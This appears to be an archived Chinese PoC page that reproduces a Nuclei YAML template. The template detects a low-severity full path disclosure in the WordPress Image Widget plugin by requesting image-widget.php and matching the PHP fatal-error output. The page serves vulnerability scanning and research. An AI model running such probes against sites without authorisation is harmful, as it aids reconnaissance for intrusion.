---
title: 'wp-image-widget-fpd: Image Widget - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: wp-image-widget-fpd
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-image-widget-fpd.yaml
biupoc_url: https://poc.biu.life/ti/flAI7DUzk-im2grhI4on-JfTeZ4xN0NN_wGM8IqYVF-JRqILk6LVlNpB76hl31t5I8pNHS53Raax8CS4iS5m57y2Hy1z6QbsqM4
references:
- https://pentest-tools.com/vulnerabilities-exploits/image-widget-full-path-disclosure_28384
- https://github.com/projectdiscovery/nuclei-templates/pull/14460
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://raw.githubusercontent.com/r00tmars/ExploitOnCLI/master/update/exploit4arab.txt
---

# wp-image-widget-fpd: Image Widget - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/flAI7DUzk-im2grhI4on-JfTeZ4xN0NN_wGM8IqYVF-JRqILk6LVlNpB76hl31t5I8pNHS53Raax8CS4iS5m57y2Hy1z6QbsqM4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wp-image-widget-fpd
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Image Widget WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-image-widget-fpd

info:
  name: Image Widget - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    Image Widget WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain sever file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/image-widget/
  metadata:
    verified: true
    max-requests: 1
    publicwww-query: "/wp-content/plugins/image-widget/"
  tags: debug,wordpress,wp,wp-plugin,image-widget,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/plugins/image-widget/image-widget.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "Uncaught Error", "image-widget")'
        condition: and
# digest: 4a0a00473045022100c6113a1f798ef628fd87de84879bc849dcecd4751b4a8634826a40ea1211854902202957cd1ba1426a97a5ec1d891cf33d0df0dfb1ac544092f468336a7d75d66647:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-image-widget-fpd-image-widget-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-image-widget-fpd-image-widget-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-image-widget-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/image-widget-full-path-disclosure_28384
- https://github.com/projectdiscovery/nuclei-templates/pull/14460
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://raw.githubusercontent.com/r00tmars/ExploitOnCLI/master/update/exploit4arab.txt
